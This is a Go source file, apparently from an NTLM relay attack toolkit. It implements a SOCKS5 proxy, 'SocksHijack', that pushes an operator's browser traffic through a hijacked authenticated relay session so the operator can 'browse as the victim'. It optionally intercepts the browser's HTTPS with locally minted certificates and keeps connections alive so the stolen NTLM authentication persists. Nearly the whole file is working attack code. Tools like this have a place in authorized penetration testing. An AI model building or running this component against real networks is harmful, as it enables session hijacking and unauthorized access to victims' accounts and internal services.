package relay

import (
	"bufio"
	"crypto/tls"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"strconv"
	"sync"
)

// SOCKS5 constants (RFC 1928) — enough of the protocol for browser proxying.
const (
	socks5Version = 0x05
	socksNoAuth   = 0x00
	socksCmdConn  = 0x01
	socksOK       = 0x00
	socksReserved = 0x00

	atypIPv4   = 0x01
	atypDomain = 0x03
	atypIPv6   = 0x04
)

// picker resolves which authenticated session an incoming browser connection
// should be hijacked onto. Stage 1 uses Manager.Auto (single-session
// auto-select); an operator picker UI is a documented follow-up.
type picker func() (*RelaySession, error)

// SocksHijack is a minimal SOCKS5 proxy that forwards the operator's browser
// HTTP requests over an authenticated relay session ("browse as the victim").
//
// Plaintext HTTP browsing works directly. HTTPS-target browsing is handled by an
// optional local TLS MITM of the operator's browser connection (SetMITM): the
// browser's TLS is terminated with a minted leaf cert, the plaintext HTTP inside
// is forwarded over the authenticated relay, and the response is re-encrypted
// back to the browser. See MITMCA for the honesty scope (operator must trust the
// ephemeral CA — this is a local intercept, not a trust bypass).
type SocksHijack struct {
	pick picker
	log  Logf
	mitm *MITMCA // nil = plaintext-only

	mu  sync.Mutex
	ln  net.Listener
	off bool
}

// NewSocksHijack builds a hijack proxy that routes to the session chosen by pick.
func NewSocksHijack(pick picker, log Logf) *SocksHijack {
	if log == nil {
		log = func(string, ...any) {}
	}
	return &SocksHijack{pick: pick, log: log}
}

// SetMITM enables HTTPS-target browsing by terminating the operator's browser
// TLS with certs minted by ca. Call before Serve.
func (h *SocksHijack) SetMITM(ca *MITMCA) { h.mitm = ca }

// NewSocksHijackAuto is the common case: auto-select the sole session from mgr.
func NewSocksHijackAuto(mgr *Manager, log Logf) *SocksHijack {
	return NewSocksHijack(func() (*RelaySession, error) {
		if s, ok := mgr.Auto(); ok {
			return s, nil
		}
		return nil, fmt.Errorf("relay: no single session to auto-select (use a picker)")
	}, log)
}

// Serve accepts browser connections until the listener is closed.
func (h *SocksHijack) Serve(ln net.Listener) error {
	h.mu.Lock()
	h.ln = ln
	h.mu.Unlock()
	for {
		conn, err := ln.Accept()
		if err != nil {
			h.mu.Lock()
			off := h.off
			h.mu.Unlock()
			if off {
				return nil
			}
			return err
		}
		go h.handle(conn)
	}
}

// Close stops the proxy.
func (h *SocksHijack) Close() error {
	h.mu.Lock()
	h.off = true
	ln := h.ln
	h.mu.Unlock()
	if ln != nil {
		return ln.Close()
	}
	return nil
}

func (h *SocksHijack) handle(conn net.Conn) {
	defer conn.Close()
	br := bufio.NewReader(conn)

	dst, err := socksHandshake(br, conn)
	if err != nil {
		h.log("relay/socks: handshake: %v", err)
		return
	}

	session, err := h.pick()
	if err != nil {
		h.log("relay/socks: pick session: %v", err)
		return
	}
	hij, err := session.Hijacker()
	if err != nil {
		h.log("relay/socks: hijacker: %v", err)
		return
	}

	// If MITM is enabled and the browser opens the tunnel with a TLS ClientHello
	// (record type 0x16), terminate its TLS locally and forward the plaintext
	// HTTP inside over the authenticated relay.
	if h.mitm != nil {
		if first, perr := br.Peek(1); perr == nil && first[0] == 0x16 {
			tconn := tls.Server(&prefaceConn{Conn: conn, r: br}, h.mitm.serverTLSConfig(dst))
			if err := tconn.Handshake(); err != nil {
				h.log("relay/socks: browser TLS handshake (%s): %v", dst, err)
				return
			}
			defer tconn.Close()
			h.pump(bufio.NewReader(tconn), tconn, hij)
			return
		}
	}

	h.pump(br, conn, hij)
}

// pump forwards HTTP requests read off the browser tunnel over the authenticated
// connection, preserving keep-alive so NTLM's per-connection auth holds.
func (h *SocksHijack) pump(br *bufio.Reader, w io.Writer, hij Hijacker) {
	for {
		req, err := http.ReadRequest(br)
		if err != nil {
			if err != io.EOF {
				h.log("relay/socks: read browser request: %v", err)
			}
			return
		}
		resp, err := hij.RoundTrip(req)
		if err != nil {
			h.log("relay/socks: roundtrip: %v", err)
			writeStatus(w, http.StatusBadGateway)
			return
		}
		if err := resp.Write(w); err != nil {
			h.log("relay/socks: write response: %v", err)
			return
		}
	}
}

// prefaceConn is a net.Conn whose reads are served from a bufio.Reader that has
// already buffered the connection's opening bytes (so tls.Server sees the peeked
// ClientHello). Writes and lifecycle pass through to the underlying conn.
type prefaceConn struct {
	net.Conn
	r io.Reader
}

func (c *prefaceConn) Read(p []byte) (int, error) { return c.r.Read(p) }

// socksHandshake performs the SOCKS5 greeting + CONNECT reply and returns the
// requested destination "host:port". The relay's Hijacker already targets the
// real host, so the CONNECT target only opens the tunnel — but we keep it for
// the TLS-MITM SNI fallback when the browser presents no ServerName.
func socksHandshake(br *bufio.Reader, conn net.Conn) (string, error) {
	// Greeting: VER, NMETHODS, METHODS...
	ver, err := br.ReadByte()
	if err != nil {
		return "", err
	}
	if ver != socks5Version {
		return "", fmt.Errorf("unsupported SOCKS version 0x%02x", ver)
	}
	nMethods, err := br.ReadByte()
	if err != nil {
		return "", err
	}
	if _, err := io.CopyN(io.Discard, br, int64(nMethods)); err != nil {
		return "", err
	}
	// Offer no-auth.
	if _, err := conn.Write([]byte{socks5Version, socksNoAuth}); err != nil {
		return "", err
	}

	// Request: VER, CMD, RSV, ATYP, ADDR, PORT
	hdr := make([]byte, 4)
	if _, err := io.ReadFull(br, hdr); err != nil {
		return "", err
	}
	if hdr[0] != socks5Version {
		return "", fmt.Errorf("bad request version 0x%02x", hdr[0])
	}
	if hdr[1] != socksCmdConn {
		replySocks(conn, 0x07) // command not supported
		return "", fmt.Errorf("unsupported SOCKS command 0x%02x", hdr[1])
	}
	host, err := readSocksAddr(br, hdr[3])
	if err != nil {
		return "", err
	}
	var port [2]byte
	if _, err := io.ReadFull(br, port[:]); err != nil {
		return "", err
	}
	// Success reply with a zero BND.ADDR/BND.PORT (IPv4 0.0.0.0:0).
	replySocks(conn, socksOK)
	return net.JoinHostPort(host, strconv.Itoa(int(binary.BigEndian.Uint16(port[:])))), nil
}

func readSocksAddr(br *bufio.Reader, atyp byte) (string, error) {
	switch atyp {
	case atypIPv4:
		b := make([]byte, 4)
		if _, err := io.ReadFull(br, b); err != nil {
			return "", err
		}
		return net.IP(b).String(), nil
	case atypIPv6:
		b := make([]byte, 16)
		if _, err := io.ReadFull(br, b); err != nil {
			return "", err
		}
		return net.IP(b).String(), nil
	case atypDomain:
		n, err := br.ReadByte()
		if err != nil {
			return "", err
		}
		b := make([]byte, int(n))
		if _, err := io.ReadFull(br, b); err != nil {
			return "", err
		}
		return string(b), nil
	default:
		return "", fmt.Errorf("unsupported SOCKS atyp 0x%02x", atyp)
	}
}

// replySocks writes a SOCKS5 reply with the given status and a zero bound addr.
func replySocks(conn net.Conn, status byte) {
	reply := []byte{socks5Version, status, socksReserved, atypIPv4, 0, 0, 0, 0, 0, 0}
	binary.BigEndian.PutUint16(reply[8:10], 0)
	conn.Write(reply)
}
